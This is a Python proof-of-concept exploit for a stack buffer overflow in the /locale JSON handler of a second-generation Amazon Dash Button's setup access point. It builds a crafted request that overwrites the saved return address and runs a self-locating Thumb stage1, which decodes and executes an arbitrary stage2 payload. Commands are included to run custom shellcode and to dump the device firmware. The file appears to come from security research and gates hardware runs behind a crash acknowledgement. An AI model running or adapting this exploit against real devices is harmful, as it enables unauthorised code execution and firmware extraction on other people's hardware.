#!/usr/bin/env python3
"""Amazon Dash Button 6.0.195 setup-AP exploit PoC.

The target is a second-generation Amazon Dash Button (JK76PL) running
firmware 60019520_JP / 6.0.195 while it exposes its setup SoftAP.

Commands:
  selftest       Reproduce the recorded payload bytes without hardware.
  check          Check that GET / answers on the setup AP.
  run-stage2     Run a supplied Thumb stage2 through the /locale overflow.
  firmware-dump  Run the bundled read-only firmware disclosure payload.

Only the Python standard library is used. Hardware commands are limited to
one firmware and require an explicit --allow-crash acknowledgement.
"""

from __future__ import annotations

import argparse
import hashlib
import http.client
import json
import socket
import sys
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any


DEFAULT_HOST = "192.168.0.1"
DEFAULT_PORT = 80

HERE = Path(__file__).resolve().parent
PAYLOAD_DIR = HERE / "payloads"
STAGE1_PATH = PAYLOAD_DIR / "stage1_selfloc_hexdecoder.bin"
DUMP_STAGE2_PATH = PAYLOAD_DIR / "stage2_http_dump_flash_live_8c.bin"
MARKER_STAGE2_PATH = PAYLOAD_DIR / "stage2_http_marker_417a9c.bin"

# Recorded from the live 6.0.195 request that produced the bundled capture.
RECORDED_REQUEST_LEN = 778
RECORDED_REQUEST_SHA256 = (
    "7f7b8220b95a3e4315c7b8fe0d01cc31bb290949f9d434bf9a11bec936dad874"
)

RAW_DUMP_LEN = 508068
RAW_DUMP_SHA256 = (
    "d34fbafe7975c7b8dae12e2e514a47c27a1391bbd4e5241ff4b5bc0c565ee979"
)
FIRMWARE_LEN = 507904
FIRMWARE_SHA256 = (
    "58389f5674c210b6cab1dcaf85bb9251307d45e58cc360404410d17ab0815c97"
)

STOCK_RESPONSE = (
    b"HTTP/1.1 406  \r\n"
    b"Content-Type: text/html\r\n"
    b"Content-Length: 0\r\n"
    b"\r\n"
)
INJECTED_DUMP_HEADER = (
    b"HTTP/1.1 200 OK\r\n"
    b"Content-Type: application/octet-stream\r\n"
    b"Content-Length: 507904\r\n"
    b"Connection: close\r\n"
    b"\r\n"
)


class ProbeError(RuntimeError):
    """The target could not be reached or the exchange failed."""


def sha256hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_locale_combined_payload(
    stage1_raw: bytes,
    stage2: bytes,
    *,
    count: int = 30,
    payload_index: int = 29,
) -> tuple[bytes, int, dict[str, int]]:
    """Build the recorded 30-member /locale body for firmware 6.0.195.

    The unchecked JSON decoder writes value pointers past the end of its
    stack frame. With these offsets, value[29] overlaps saved LR. The value
    is laid out as:

        quote (0x22) + 0x32 + self-locating stage1 + padding + hex(stage2)

    The preceding JSON opening quote (0x22) and first payload byte (0x32)
    form the harmless Thumb instruction ``adds r2, #0x22``. Execution then
    runs stage1, which decodes the inline hex to aligned executable memory
    and branches to stage2.
    """
    if not 1 <= count <= 30:
        raise ValueError("count must be between 1 and 30")
    if not 0 <= payload_index < count:
        raise ValueError("payload_index must be between 0 and count-1")
    if len(stage1_raw) < 8 or len(stage1_raw) > 200:
        raise ValueError("unexpected stage1 length")
    if not stage2:
        raise ValueError("stage2 must not be empty")

    forbidden = {b for b in stage1_raw if b in (0x00, 0x22, 0x5C)}
    if forbidden:
        names = ", ".join(f"0x{b:02x}" for b in sorted(forbidden))
        raise ValueError(f"stage1 contains forbidden JSON-string bytes: {names}")
    if stage1_raw[:4] != bytes.fromhex("78463030"):
        raise ValueError("stage1 is not the expected self-locating variant")

    buf = bytearray(b"{")
    trigger_offset: int | None = None
    hex_offset: int | None = None
    pad_after = 0
    imm8 = 0
    for i in range(count):
        if i:
            buf += b","
        buf += f'"k{i}":'.encode("ascii")
        if i == payload_index:
            # The quote + first payload byte must start at an even address,
            # and the first payload byte (0x32) at an odd address. Try up to
            # three padding spaces to satisfy that parity.
            candidate = 0
            for n in range(4):
                candidate = len(buf) + n + 1
                if candidate % 2 == 1:
                    break
            raw_start = candidate + 1
            stage1_len = len(stage1_raw)
            pad_after = (-(raw_start + stage1_len)) % 4
            imm8 = stage1_len + pad_after - 4
            if not 0 <= imm8 <= 255:
                raise RuntimeError("stage1 PC-relative offset out of range")

            raw = bytearray(stage1_raw)
            raw[2] = imm8
            blob = (
                b"\x32"
                + bytes(raw)
                + b"A" * pad_after
                + stage2.hex().encode("ascii")
            )
            if any(b in (0x00, 0x22, 0x5C) for b in blob):
                raise RuntimeError("combined payload has forbidden JSON-string bytes")
            buf += b" " * n + b'"' + blob + b'"'
            trigger_offset = candidate
            hex_offset = raw_start + stage1_len + pad_after
        else:
            buf += f'"v{i}"'.encode("ascii")
    buf += b"}"

    if trigger_offset is None or hex_offset is None:
        raise RuntimeError("failed to place the combined payload")
    if len(buf) > 1499:
        raise ValueError(
            f"body is {len(buf)} bytes, over the 1499-byte HTTP request buffer"
        )
    if trigger_offset % 2 != 1:
        raise RuntimeError("trigger offset is not odd")
    if hex_offset % 4 != 0:
        raise RuntimeError("decoded stage2 would not be 4-byte aligned")

    layout = {
        "hex_offset": hex_offset,
        "pad_after_stage1": pad_after,
        "imm8": imm8,
        "payload_len": len(stage2),
    }
    return bytes(buf), trigger_offset, layout


def _load_bundled_stage1() -> bytes:
    return STAGE1_PATH.read_bytes()


def _check_alive(args: argparse.Namespace) -> bool:
    connection = http.client.HTTPConnection(args.host, args.port, timeout=args.timeout)
    try:
        connection.request("GET", "/")
        response = connection.getresponse()
        response.read()
        return response.status == 200
    except (OSError, http.client.HTTPException):
        return False
    finally:
        connection.close()


def _new_run_dir(args: argparse.Namespace, label: str) -> Path:
    base = Path(args.runs_dir).expanduser() if args.runs_dir else HERE.parent / "runs"
    stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    root = base / f"{stamp}-{label}"
    candidate = root
    suffix = 1
    while candidate.exists():
        candidate = root.with_name(f"{root.name}-{suffix}")
        suffix += 1
    candidate.mkdir(parents=True)
    return candidate


def _execute_stage2(
    args: argparse.Namespace,
    stage2: bytes,
    *,
    allow_crash: bool,
    listen_timeout: float,
    label: str,
    skip_probe: bool = False,
) -> tuple[Path, bytes, str, float]:
    if not allow_crash:
        raise ProbeError(
            "hardware payload execution requires --allow-crash: "
            "it can crash or hang the button and is for a dedicated test unit only"
        )
    if listen_timeout <= 0:
        raise ValueError("listen timeout must be positive")

    stage1 = _load_bundled_stage1()
    body, trigger_offset, layout = build_locale_combined_payload(stage1, stage2)
    if body[trigger_offset - 1] != 0x22 or body[trigger_offset] != 0x32:
        raise RuntimeError("trigger prefix is not aligned as expected")
    if (trigger_offset + 1) % 2 != 0 or layout["hex_offset"] % 4 != 0:
        raise RuntimeError("stage1 or stage2 alignment is wrong")

    if not skip_probe and not _check_alive(args):
        raise ProbeError(
            f"GET http://{args.host}:{args.port}/ did not return HTTP 200; "
            "put the button in setup AP mode and check --host"
        )

    run_dir = _new_run_dir(args, label)
    (run_dir / "request_body.json").write_bytes(body)
    request = (
        "POST /locale HTTP/1.1\r\n"
        f"Host: {args.host}\r\n"
        "Content-Type: application/json\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii") + body

    raw = bytearray()
    reason = "not-started"
    started = time.monotonic()
    sock: socket.socket | None = None
    try:
        sock = socket.create_connection((args.host, args.port), timeout=args.timeout)
        sock.sendall(request)
        sock.settimeout(listen_timeout)
        while True:
            try:
                part = sock.recv(65536)
            except socket.timeout:
                reason = "idle-timeout"
                break
            if not part:
                reason = "eof"
                break
            raw += part
    except OSError as exc:
        reason = f"socket-error: {type(exc).__name__}: {exc}"
    finally:
        if sock is not None:
            sock.close()
    elapsed = time.monotonic() - started
    raw_bytes = bytes(raw)
    (run_dir / "response.raw").write_bytes(raw_bytes)

    meta: dict[str, Any] = {
        "host": args.host,
        "port": args.port,
        "body_len": len(body),
        "trigger_offset": trigger_offset,
        "stage1_len": len(stage1),
        "stage2_len": len(stage2),
        "stage2_sha256": sha256hex(stage2),
        "hex_offset": layout["hex_offset"],
        "pad_after_stage1": layout["pad_after_stage1"],
        "stage1_pc_imm8": layout["imm8"],
        "raw_len": len(raw_bytes),
        "raw_sha256": sha256hex(raw_bytes),
        "reason": reason,
        "elapsed_s": elapsed,
    }
    (run_dir / "meta.json").write_text(
        json.dumps(meta, indent=2) + "\n", encoding="utf-8"
    )
    return run_dir, raw_bytes, reason, elapsed


def cmd_selftest(args: argparse.Namespace) -> int:
    stage1 = _load_bundled_stage1()
    recorded = (HERE.parent / "evidence" / "firmware-dump" / "request_body.bin")
    if not recorded.is_file():
        print("[!] evidence/firmware-dump/request_body.bin is missing")
        return 1

    dump_stage2 = DUMP_STAGE2_PATH.read_bytes()
    body, trigger_offset, layout = build_locale_combined_payload(
        stage1, dump_stage2
    )
    if body != recorded.read_bytes():
        print("[!] generated dump request does not match the recorded body")
        return 1
    if len(body) != RECORDED_REQUEST_LEN or sha256hex(body) != RECORDED_REQUEST_SHA256:
        print("[!] generated dump request metadata differs from the recording")
        return 1
    if trigger_offset != 337 or layout != {
        "hex_offset": 392,
        "pad_after_stage1": 2,
        "imm8": 50,
        "payload_len": 192,
    }:
        print("[!] generated dump layout differs from the recorded capture")
        return 1

    marker_body, marker_offset, marker_layout = build_locale_combined_payload(
        stage1, MARKER_STAGE2_PATH.read_bytes()
    )
    if len(marker_body) != 634 or marker_offset != 337:
        print("[!] marker request layout is wrong")
        return 1
    if marker_layout["hex_offset"] != 392 or marker_layout["payload_len"] != 120:
        print("[!] marker inline-hex layout is wrong")
        return 1

    print(
        "[+] dump request: byte-identical to the recorded 778-byte live request"
    )
    print(f"[+] dump request SHA-256: {RECORDED_REQUEST_SHA256}")
    print("[+] marker request: 634 bytes, stage2=120, inline hex offset=392")
    print("[+] offline self-test passed")
    return 0


def cmd_check(args: argparse.Namespace) -> int:
    connection = http.client.HTTPConnection(args.host, args.port, timeout=args.timeout)
    try:
        connection.request("GET", "/")
        response = connection.getresponse()
        body = response.read()
    except (OSError, http.client.HTTPException) as exc:
        print(f"[!] cannot reach http://{args.host}:{args.port}/: {exc}")
        return 2
    finally:
        connection.close()
    print(
        f"[+] GET / -> HTTP {response.status} {response.reason}, "
        f"{len(body)} response bytes"
    )
    if response.status != 200:
        print("[!] expected HTTP 200 from the setup AP")
        return 1
    return 0


def cmd_run_stage2(args: argparse.Namespace) -> int:
    try:
        stage2 = Path(args.stage2_file).read_bytes()
        run_dir, raw, reason, elapsed = _execute_stage2(
            args,
            stage2,
            allow_crash=args.allow_crash,
            listen_timeout=args.listen_timeout,
            label="stage2",
        )
    except (OSError, ValueError, RuntimeError) as exc:
        print(f"[!] {exc}")
        return 2
    print(
        f"[+] stage2 sent; received {len(raw)} bytes in {elapsed:.2f}s ({reason})"
    )
    print(f"[+] response SHA-256: {sha256hex(raw)}")
    print(f"[+] capture: {run_dir / 'response.raw'}")
    return 0 if raw else 1


def cmd_firmware_dump(args: argparse.Namespace) -> int:
    try:
        stage2 = DUMP_STAGE2_PATH.read_bytes()
        run_dir, raw, reason, elapsed = _execute_stage2(
            args,
            stage2,
            allow_crash=args.allow_crash,
            listen_timeout=args.dump_timeout,
            label="firmware-dump",
        )
    except (OSError, ValueError, RuntimeError) as exc:
        print(f"[!] {exc}")
        return 2

    print(
        f"[+] stage2 sent; received {len(raw)} bytes in {elapsed:.2f}s ({reason})"
    )
    print(f"[+] raw capture SHA-256: {sha256hex(raw)}")
    print(f"[+] capture: {run_dir / 'response.raw'}")

    if len(raw) != RAW_DUMP_LEN or sha256hex(raw) != RAW_DUMP_SHA256:
        print(
            f"[!] capture does not match the verified recording "
            f"(expected {RAW_DUMP_LEN} bytes, {RAW_DUMP_SHA256})"
        )
        return 1

    prefix = STOCK_RESPONSE + INJECTED_DUMP_HEADER
    if not raw.startswith(prefix):
        print("[!] the 164-byte response prefix is not the recorded prefix")
        return 1
    firmware = raw[len(prefix) :]
    if len(firmware) != FIRMWARE_LEN or sha256hex(firmware) != FIRMWARE_SHA256:
        print("[!] extracted bytes do not match the recorded firmware image")
        return 1

    firmware_path = run_dir / "firmware-0x404000-507904.bin"
    firmware_path.write_bytes(firmware)
    print(f"[+] extracted firmware: {len(firmware)} bytes")
    print(f"[+] firmware SHA-256: {FIRMWARE_SHA256}")
    print(f"[+] firmware: {firmware_path}")
    return 0


def build_parser() -> argparse.ArgumentParser:
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument(
        "--host", default=argparse.SUPPRESS, help=f"target address (default: {DEFAULT_HOST})"
    )
    common.add_argument(
        "--port", type=int, default=argparse.SUPPRESS, help=f"target HTTP port (default: {DEFAULT_PORT})"
    )
    common.add_argument(
        "--timeout",
        type=float,
        default=argparse.SUPPRESS,
        help="TCP connect timeout in seconds (default: 5)",
    )
    common.add_argument(
        "--runs-dir",
        default=argparse.SUPPRESS,
        help="directory for captured runs (default: ./runs beside poc/)",
    )

    parser = argparse.ArgumentParser(
        description="Amazon Dash Button 6.0.195 setup-AP exploit proof of concept",
        parents=[common],
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.set_defaults(
        host=DEFAULT_HOST,
        port=DEFAULT_PORT,
        timeout=5.0,
        runs_dir=None,
    )
    sub = parser.add_subparsers(dest="command", required=True)

    p = sub.add_parser(
        "selftest",
        parents=[common],
        help="verify that the payload builder reproduces recorded captures",
    )
    p.set_defaults(func=cmd_selftest)

    p = sub.add_parser(
        "check",
        parents=[common],
        help="read-only check that GET / answers on the setup AP",
    )
    p.set_defaults(func=cmd_check)

    p = sub.add_parser(
        "run-stage2",
        parents=[common],
        help="execute a custom Thumb stage2 through the /locale overflow",
    )
    p.add_argument("--stage2-file", required=True, help="raw stage2 Thumb payload")
    p.add_argument(
        "--listen-timeout",
        type=float,
        default=8.0,
        help="idle seconds to keep reading the injected connection",
    )
    p.add_argument(
        "--skip-probe",
        action="store_true",
        help="skip the preliminary GET / reachability check",
    )
    p.add_argument(
        "--allow-crash",
        action="store_true",
        help="required acknowledgement that the target may hang or crash",
    )
    p.set_defaults(func=cmd_run_stage2)

    p = sub.add_parser(
        "firmware-dump",
        parents=[common],
        help="run the bundled read-only firmware disclosure payload",
    )
    p.add_argument(
        "--dump-timeout",
        type=float,
        default=180.0,
        help="idle seconds allowed for the stream to finish",
    )
    p.add_argument(
        "--allow-crash",
        action="store_true",
        help="required acknowledgement that the target may hang or crash",
    )
    p.set_defaults(func=cmd_firmware_dump)

    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if not 0 < args.port < 65536:
        parser.error("--port must be between 1 and 65535")
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    try:
        return int(args.func(args))
    except KeyboardInterrupt:
        print("\n[!] interrupted")
        return 130


if __name__ == "__main__":
    sys.exit(main())
